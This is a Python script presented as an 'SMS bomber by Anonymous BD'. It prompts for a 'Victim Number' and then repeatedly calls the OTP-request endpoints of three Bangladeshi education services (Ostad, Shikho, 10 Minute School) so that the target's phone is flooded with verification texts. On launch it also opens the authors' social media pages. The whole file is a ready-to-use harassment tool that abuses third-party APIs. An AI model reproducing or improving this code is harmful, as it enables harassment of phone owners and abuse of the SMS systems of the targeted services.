import requests
import time
import os
import platform

# ========== 🔥 SOCIAL LINKS ==========
SOCIAL_LINKS = [
    "https://facebook.com/AnonymousBDpage1",
    "https://t.me/anonymousBdX",
    "https://youtube.com/@anonymousbd71x"
]

def open_social_links():
    for link in SOCIAL_LINKS:
        try:
            os.system(f"xdg-open {link} > /dev/null 2>&1")
        except:
            pass  # Ignore if not supported (e.g., on Windows)

# ========== 🎨 BANNER ==========
def clear_screen():
    if platform.system() == "Windows":
        os.system("cls")
    else:
        os.system("clear")

def banner():
    clear_screen()
    print("\033[1;96m" + "="*40)
    print("     🔥 SMS BOMBER BY ANONYMOUS BD 🔥")
    print("="*40 + "\033[0m")
    print("\033[1;93m░█▀▀█ ▒█▄░▒█ ▒█░░▒█ ▒█▀▄▀█ ▒█▀▀▀█")
    print("▒█▄▄█ ▒█▒█▒█ ▒█▄▄▄█ ▒█▒█▒█ ░▀▀▀▄▄")
    print("▒█░▒█ ▒█░░▀█ ░░▒█░░ ▒█░░▒█ ▒█▄▄▄█\033[0m")
    print("\n📱 FB: facebook.com/AnonymousBDpage1")
    print("✈️ Telegram: t.me/anonymousBdX")
    print("▶️ YouTube: youtube.com/@anonymousbd71x")
    print("\033[1;96m" + "="*40 + "\033[0m\n")

# ========== 📡 API FUNCTIONS ==========

def api_ostad(number):
    try:
        url = f"https://api.ostad.app/api/v1/user/otp/login?phone=+880{number}"
        res = requests.get(url)
        print(f"[DEBUG] Ostad → {res.status_code}: {res.text}")
        return res.status_code == 200
    except Exception as e:
        print(f"[ERROR] Ostad API: {e}")
        return False

def api_shikho(number):
    try:
        url = "https://api.shikho.com/api/v1/otp/send"
        headers = {"Content-Type": "application/json"}
        payload = {"phone_number": f"88{number}"}
        res = requests.post(url, json=payload, headers=headers)
        print(f"[DEBUG] Shikho → {res.status_code}: {res.text}")
        return res.status_code == 200
    except Exception as e:
        print(f"[ERROR] Shikho API: {e}")
        return False

def api_10ms(number):
    try:
        url = "https://api.10minuteschool.com/v1/auth/request-otp/"
        headers = {"Content-Type": "application/json"}
        payload = {"phone": f"+880{number}"}
        res = requests.post(url, json=payload, headers=headers)
        print(f"[DEBUG] 10MS → {res.status_code}: {res.text}")
        return res.status_code == 200
    except Exception as e:
        print(f"[ERROR] 10 Minute School API: {e}")
        return False

# ========== 🔁 ONE ROUND ==========

def send_round(number):
    sent = 0
    print("[•] Ostad API:", "✔" if api_ostad(number) else "✘")
    sent += 1 if api_ostad(number) else 0

    print("[•] Shikho API:", "✔" if api_shikho(number) else "✘")
    sent += 1 if api_shikho(number) else 0

    print("[•] 10 Minute School API:", "✔" if api_10ms(number) else "✘")
    sent += 1 if api_10ms(number) else 0

    return sent

# ========== ▶️ MAIN ==========

def main():
    open_social_links()
    banner()
    
    number = input("📱 Victim Number (without +88): ").strip()
    if not number.isdigit() or len(number) != 11 or not number.startswith("01"):
        print("❌ Invalid number. Use format: 01XXXXXXXXX")
        return
    
    try:
        rounds = int(input("💣 Number of SMS to Send: "))
        delay = float(input("⏱️ Delay between rounds (sec): "))
    except:
        print("❌ Invalid input for rounds or delay.")
        return

    total_sent = 0
    for i in range(rounds):
        print(f"\n🚀 Round {i+1}...")
        sent = send_round(number)
        total_sent += sent
        print(f"✅ Sent this round: {sent}")
        time.sleep(delay)

    print(f"\n🎉 Total SMS Sent: {total_sent}")

if __name__ == "__main__":
    main()
